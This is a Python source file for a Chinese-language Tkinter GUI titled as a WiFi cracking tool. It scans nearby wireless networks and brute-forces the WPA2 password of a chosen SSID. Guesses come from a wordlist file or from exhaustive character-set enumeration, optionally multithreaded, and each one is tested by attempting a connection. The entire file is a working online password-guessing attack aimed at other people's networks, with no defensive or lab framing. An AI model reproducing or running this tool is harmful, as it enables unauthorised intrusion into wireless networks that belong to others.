import pywifi
import time
from pywifi import const
from tkinter import *
from tkinter import ttk
from threading import Lock
from threading import Thread
import threading
import datetime
import tkinter.filedialog
import tkinter.messagebox 
from tkinter import messagebox as box

desk = {

    #控制线程结束变量
    'sign' : False

}
# 先实例化，创建一个对象，deskLock是数据对象的名字
deskLock = Lock()


class MY_GUI():
    def __init__(self, init_window_name):
        self.init_window_name = init_window_name
        # 密码文件路径
        self.get_value = StringVar()  # 设置可变内容
        # 获取破解wifi账号
        self.get_wifi_value = StringVar()
        # 获取wifi密码
        self.get_wifimm_value = StringVar()

        #是否开启字符集暴力破解
        self.open_zf = StringVar()
        #是否开启多线程字符集暴力破解
        self.open_more_zf = StringVar()
        # 获取字符集最短长度
        self.get_wifimm_minlen = StringVar()
        # 获取字符集最长长度
        self.get_wifimm_maxlen = StringVar()
        # 获取字符集
        self.get_wifimm_zf = StringVar()
        

        # 抓取网卡接口
        self.wifi = pywifi.PyWiFi()
        # 抓取第一个无线网卡
        self.iface = self.wifi.interfaces()[0]
        # 测试链接断开所有链接
        self.iface.disconnect()
        #time.sleep(1)  # 休眠1秒
        # 测试网卡是否属于断开状态
        assert self.iface.status() in \
               [const.IFACE_DISCONNECTED, const.IFACE_INACTIVE]




    def __str__(self):
        # 自动会调用的函数，返回自身的网卡
        return '(WIFI:%s,%s)' % (self.wifi, self.iface.name())




    # 设置窗口
    def set_init_window(self):
        self.init_window_name.title("WIFI破解工具")
        self.init_window_name.geometry('+500+200')
        
        labelframe = LabelFrame(width=400, height=400, text="配置")  # 框架，以下对象都是对于labelframe中添加的
        labelframe.grid(column=0, row=0, padx=10, pady=10)
        
        self.search = Button(labelframe, text="搜索附近WiFi", command=self.scans_wifi_list)
        self.search.grid(column=0, row=0)
        
        self.pojie = Button(labelframe, text="开始破解", command=self.readPassWord)
        self.pojie.grid(column=1, row=0)
        
        self.label = Label(labelframe, text="目录路径：")
        self.label.grid(column=0, row=1)
        
        self.path = Entry(labelframe, width=12, textvariable=self.get_value)
        self.path.grid(column=1, row=1)
        
        self.file = Button(labelframe, text="添加密码文件目录", command=self.add_mm_file)
        self.file.grid(column=2, row=1)

        #1为选中，0为不选，默认开启字符集模式
        self.open_zf.set(1)
        self.chk_zf = Checkbutton(labelframe, text="开启字符集模式",var=self.open_zf)
        self.chk_zf.grid(column=0, row=2)
        
        #1为选中，0为不选，默认关闭多线程模式
        self.open_more_zf.set(0)
        self.chk_more_zf = Checkbutton(labelframe,bd=1,text="开启多线程字符集模式（速度快但是不稳定）",var=self.open_more_zf)
        self.chk_more_zf.grid(column=1, row=2,columnspan=2)
        
        self.wifi_mm_minlen_text = Label(labelframe, text="最短字符长度：")
        self.wifi_mm_minlen_text.grid(column=0, row=3)
        
        self.wifi_mm_minlen = Spinbox(labelframe, from_=1, to=100,width=5, textvariable=self.get_wifimm_minlen)
        self.wifi_mm_minlen.grid(column=1, row=3)
        
        self.wifi_mm_maxlen_text = Label(labelframe, text="最长字符长度：")
        self.wifi_mm_maxlen_text.grid(column=2, row=3)
        
        self.wifi_mm_maxlen = Spinbox(labelframe, from_=1, to=100,width=5, textvariable=self.get_wifimm_maxlen)
        self.wifi_mm_maxlen.grid(column=3, row=3)
        
        self.wifi_mm_zf_text = Label(labelframe, text="字符集：")
        self.wifi_mm_zf_text.grid(column=0, row=4)
        
        self.wifi_mm_zf = Entry(labelframe, textvariable=self.get_wifimm_zf)
        self.wifi_mm_zf.grid(column=1, row=4,sticky=E+W)

        self.wifi_text = Label(labelframe, text="WiFiSSID：")
        self.wifi_text.grid(column=0, row=5)
        
        self.wifi_input = Entry(labelframe, width=12, textvariable=self.get_wifi_value)
        self.wifi_input.grid(column=1, row=5,sticky=E+W)

        self.wifi_mm_text = Label(labelframe, text="WiFi密码：")
        self.wifi_mm_text.grid(column=2, row=5)
        
        self.wifi_mm_input = Entry(labelframe,width=10, textvariable=self.get_wifimm_value)
        self.wifi_mm_input.grid(column=3, row=5,sticky=W)
        
        self.wifi_labelframe = LabelFrame(text="wifi列表")
        self.wifi_labelframe.grid(column=0, row=6, columnspan=4, sticky=N+S+E+W)
        
        # 定义树形结构与滚动条
        self.wifi_tree = ttk.Treeview(self.wifi_labelframe, show="headings", columns=("a", "b", "c", "d"))
        
        self.vbar = ttk.Scrollbar(self.wifi_labelframe, orient=VERTICAL, command=self.wifi_tree.yview)
        
        self.wifi_tree.configure(yscrollcommand=self.vbar.set)
        
        # 表格的标题
        self.wifi_tree.column("a", width=50, anchor="center")
        self.wifi_tree.column("b", width=100, anchor="center")
        self.wifi_tree.column("c", width=100, anchor="center")
        self.wifi_tree.column("d", width=100, anchor="center")
        self.wifi_tree.heading("a", text="WiFiID")
        self.wifi_tree.heading("b", text="SSID")
        self.wifi_tree.heading("c", text="BSSID")
        self.wifi_tree.heading("d", text="信号强度")
        self.wifi_tree.grid(row=4, column=0, sticky=N+S+E+W)
        self.wifi_tree.bind("<Double-1>", self.onDBClick)
        self.vbar.grid(row=4, column=1, sticky=N+S)




    # 搜索wifi
    def scans_wifi_list(self):  # 扫描周围wifi列表
        #threading.Thread(target=self.dg_zf_1,args=("x"*(10),0)).start()
        #threading.Thread.self.dg_zf_1(self,"x"*(10),0).start()
##        a=self.get_wifimm_zf.get()
##        i=self.get_wifimm_minlen.get()
##        k=self.get_wifimm_maxlen.get()
##        print(self.open_zf.get())
##        print(self.open_zf.get()== '1')
##
##        print(self.get_wifimm_minlen.get())
##        print(self.get_wifimm_maxlen.get())
##        print(a[0])
##        
##        for i1 in range(int(i),int(k)):#长度遍历
##            print("当前长度为:%s" % i1)
##            self.dg_zf(a[0]*i1,0)
##        s=self.dg_zf(4,a[0]*4,0)
##        print(s)
##        print(self.dg_zf(4,a[0]*4,0)

        
        # 开始扫描
        print("开始扫描附近wifi...")
        self.iface.scan()
        time.sleep(1)
        # 在若干秒后获取扫描结果
        scanres = self.iface.scan_results()
        # 统计附近被发现的热点数量
        nums = len(scanres)
        print("数量: %s" % (nums))
        # 实际数据
        self.show_scans_wifi_list(scanres)
        return scanres

    #递归遍历字符集
    def dg_zf(self,password,a):

        zf=self.get_wifimm_zf.get()
        #password = zf[0]*maxlen
        if a < len(password):
            for i in range(0,len(zf)):
                password = list(password)
                password[a]=zf[i]
                password=''.join(password)
                #print(password)#不应该在此处输出会多几行不必要的输出
                if self.dg_zf(password,a+1):
                    return True
                
        else:
            #print(password)#应当在此输出
            #字符集破解
            self.bool1 = self.connect(password, self.get_wifissid)
            if self.bool1:
                self.res = "[*] 密码正确！wifi名：%s，匹配密码：%s " % (self.get_wifissid, password)
                self.get_wifimm_value.set(password)
                tkinter.messagebox.showinfo('提示', '破解成功！！！')
                print(self.res)
                
                return True
            else:
                self.res = "[*] 密码错误！wifi名:%s，匹配密码：%s" % (self.get_wifissid, password)
                print(self.res)
                return False
            #time.sleep(3)


    #多线程递归遍历字符集1
    def dg_zf_1(self,password,a):

        # 操作共享数据前，申请获取锁
        #deskLock.acquire()
        #检查是否结束
        sign = desk['sign']
        if sign:
            return True
        # 操作共享数据前，申请获取锁
        #deskLock.release()

        zf=self.get_wifimm_zf.get()
        #password = zf[0]*maxlen
        if a < len(password)-1:
            for i in range(0,len(zf)):
                password = list(password)
                password[a]=zf[i]
                password=''.join(password)
    
                #print(password)#不应该在此处输出会多几行不必要的输出
                if self.dg_zf_1(password,a+1):
                    return True
                
        else:
            #print(password)#应当在此输出
            #字符集破解
            
             # 操作共享数据前，申请获取锁
            deskLock.acquire()
            self.bool1 = self.connect(password, self.get_wifissid)
             # 操作共享数据前，申请获取锁
            deskLock.release()
            
            if self.bool1:
                self.res = "[*] 密码正确！wifi名：%s，匹配密码：%s " % (self.get_wifissid, password)
                self.get_wifimm_value.set(password)
                tkinter.messagebox.showinfo('提示', '破解成功！！！')
                print(self.res)
                
                # 操作共享数据前，申请获取锁
                deskLock.acquire()
                #把sign设置为true
                desk['sign'] = True 
                # 操作共享数据前，申请获取锁
                deskLock.release()

                return True
            else:
                self.res = "[*] 密码错误！wifi名:%s，匹配密码：%s" % (self.get_wifissid, password)
                print(self.res)
                return False
            #time.sleep(3)

##    #多线程递归遍历字符集2倒叙
##    def dg_zf_2(self,password,a):
##        
##        # 操作共享数据前，申请获取锁
##        deskLock.acquire()
##        #检查是否结束
##        sign = desk['sign'] 
##        if sign:
##            return True
##        # 操作共享数据前，申请获取锁
##        deskLock.release()
##        
##        zf=self.get_wifimm_zf.get()
##        #password = zf[0]*maxlen
##        if a >= 0 :
##            for i in range(0,len(zf)):
##                password = list(password)
##                password[a]=zf[i]
##                password=''.join(password)
##    
##                #print(password)#不应该在此处输出会多几行不必要的输出
##                if self.dg_zf_2(password,a -1):
##                    return True
##                
##        else:
##            #print(password)#应当在此输出
##            #字符集破解
##            self.bool1 = self.connect(password, self.get_wifissid)
##            if self.bool1:
##                self.res = "[*] 密码正确！wifi名：%s，匹配密码：%s " % (self.get_wifissid, password)
##                self.get_wifimm_value.set(password)
##                tkinter.messagebox.showinfo('提示', '破解成功！！！')
##                print(self.res)
##                
##                 # 操作共享数据前，申请获取锁
##                deskLock.acquire()
##                #把sign设置为true
##                desk['sign'] = True
##                # 操作共享数据前，申请获取锁
##                deskLock.release()
##                
##                return True
##            else:
##                self.res = "[*] 密码错误！wifi名:%s，匹配密码：%s" % (self.get_wifissid, password)
##                print(self.res)
##                return False
##            #time.sleep(3)


                
    # 显示wifi列表
    def show_scans_wifi_list(self, scans_res):
        for index, wifi_info in enumerate(scans_res):
            self.wifi_tree.insert("", 'end', values=(index + 1, wifi_info.ssid, wifi_info.bssid, wifi_info.signal))




    # 添加密码文件目录
    def add_mm_file(self):
        self.filename = tkinter.filedialog.askopenfilename()
        self.get_value.set(self.filename)




    # Treeview绑定事件
    def onDBClick(self, event):
        self.sels = event.widget.selection()
        self.get_wifi_value.set(self.wifi_tree.item(self.sels, "values")[1])




    # 读取密码字典，进行匹配
    def readPassWord(self):
        self.getFilePath = self.get_value.get()
        self.get_wifissid = self.get_wifi_value.get()
        pwdfilehander = open(self.getFilePath, "r", errors="ignore")

        # 操作共享数据前，申请获取锁
        deskLock.acquire()
        #将sign设置为false防止再次破解时无法启动字符集破解
        desk['sign'] = False
        # 操作共享数据前，申请获取锁
        deskLock.release()

        
        #密码本破解
        while True:
            try:
                self.pwdStr = pwdfilehander.readline()
                self.bool1 = self.connect(self.pwdStr, self.get_wifissid)
                if self.bool1:
                    self.res = "[*] 密码正确！wifi名：%s，匹配密码：%s " % (self.get_wifissid, self.pwdStr)
                    self.get_wifimm_value.set(self.pwdStr)
                    tkinter.messagebox.showinfo('提示', '破解成功！！！')
                    print(self.res)
                    return True
                    #break
                else:
                    self.res = "[*] 密码错误！wifi名:%s，匹配密码：%s" % (self.get_wifissid, self.pwdStr)
                    print(self.res)

    
                #如果为或空！结束
                if(self.pwdStr == "!" or (not self.pwdStr) ):
                    self.res = "[*] 破解破解未成功！密码不在密码本中"
                    #tkinter.messagebox.showinfo('提示', '破解破解未成功！密码不在密码本中！')
                    print(self.res)
                    break
                #time.sleep(3)

            except:
                continue
            
        #字符集破解
        if  self.open_zf.get()=='1':
            if self.open_more_zf.get()=='1':
                self.zf_more_sreach_password()
            else:
                self.zf_sreach_password()
                



    #字符集破解反馈
    def zf_sreach_password(self):
        a=self.get_wifimm_zf.get()
        i=self.get_wifimm_minlen.get()
        k=self.get_wifimm_maxlen.get()
        for i1 in range(int(i),int(k)+1):#长度遍历
            print("当前长度为:%s" % i1)
            #单线程
            if self.dg_zf("x"*i1,0):
                return True
        self.res = "[*] 破解破解未成功！密码不在字符集中"
        #tkinter.messagebox.showinfo('提示', '破解破解未成功！密码不在字符集中')
        print(self.res)
        return False
    
    #多线程字符集破解反馈
    def zf_more_sreach_password(self):
        a=self.get_wifimm_zf.get()
        i=self.get_wifimm_minlen.get()
        k=self.get_wifimm_maxlen.get()
        for i1 in range(int(i),int(k)+1):#长度遍历
            #print("当前长度为:%s" % i1)

            #thread = []
            for i in range(0,len(a)):
                #创建 Thread 实例
                #thread.append(threading.Thread(target=self.dg_zf_1,args=("x"*(i1-1)+a[i],0)))
                thread1 =threading.Thread(target=self.dg_zf_1,args=("x"*(i1-1)+a[i],0))
                 # 启动线程运行
                thread1.start()
                #threading.Thread(target=self.dg_zf_1,args=("x"*(i1-1)+a[i],0)).start()
                 #threading.Thread.dg_zf_1("x"*(i1-1)+a[i],0).start()
                
            #print("2")
            # 等待所有线程执行完毕
            #thread1.join()
            #thread2.join()

            #print("3")
            # 操作共享数据前，申请获取锁
##            deskLock.acquire()
##            #检查是否结束
##            sign = desk['sign'] 
##            if sign:
##                return True
##            # 操作共享数据前，申请获取锁
##            deskLock.release()

        #thread1.join()
        #self.res = "[*] 破解破解未成功！密码不在字符集中"
        tkinter.messagebox.showinfo('提示', '正在进行多线程破解！无输出表示结束！')
        print(self.res)
        return False



    # 对wifi和密码进行匹配
    def connect(self, pwd_Str, wifi_ssid):
        # 创建wifi链接文件
        self.profile = pywifi.Profile()
        self.profile.ssid = wifi_ssid  # wifi名称
        self.profile.auth = const.AUTH_ALG_OPEN  # 网卡的开放
        
##        self.profile.akm.append(const.AKM_TYPE_NONE)  # 没有安全设置 wifi加密算法
##        self.profile.akm.append(const.AKM_TYUPE_WPAPSK)  # WPA wifi加密算法
##        AKM_TYPE_WPA 和AKM_TYPE_WPA2 被企业AP所使用。
        self.profile.akm.append(const.AKM_TYPE_WPA2PSK)  # WPA2 wifi加密算法
        
        self.profile.cipher = const.CIPHER_TYPE_CCMP  # 加密单元
        self.profile.key = pwd_Str  # 密码
        self.iface.remove_all_network_profiles()  # 删除所有的wifi文件
        self.tmp_profile = self.iface.add_network_profile(self.profile)  # 设定新的链接文件
        self.iface.connect(self.tmp_profile)  # 链接
        time.sleep(3)
        if self.iface.status() == const.IFACE_CONNECTED:  # 判断是否连接上
            isOK = True
        else:
            isOK = False
        self.iface.disconnect()  # 断开
        time.sleep(1)
        # 检查断开状态
        assert self.iface.status() in \
               [const.IFACE_DISCONNECTED, const.IFACE_INACTIVE]
        return isOK
##        if self.iface.status() in  [const.IFACE_CONNECTED,const.IFACE_INACTIVE]:  # 判断是否连接上
##            isOK = True
##            return isOK
##        else:
##            isOK = False
##            return isOK



def gui_start():
    init_window = Tk()
    ui = MY_GUI(init_window)
    print(ui)
    ui.set_init_window()
    init_window.mainloop()




if __name__ == "__main__":
    gui_start()
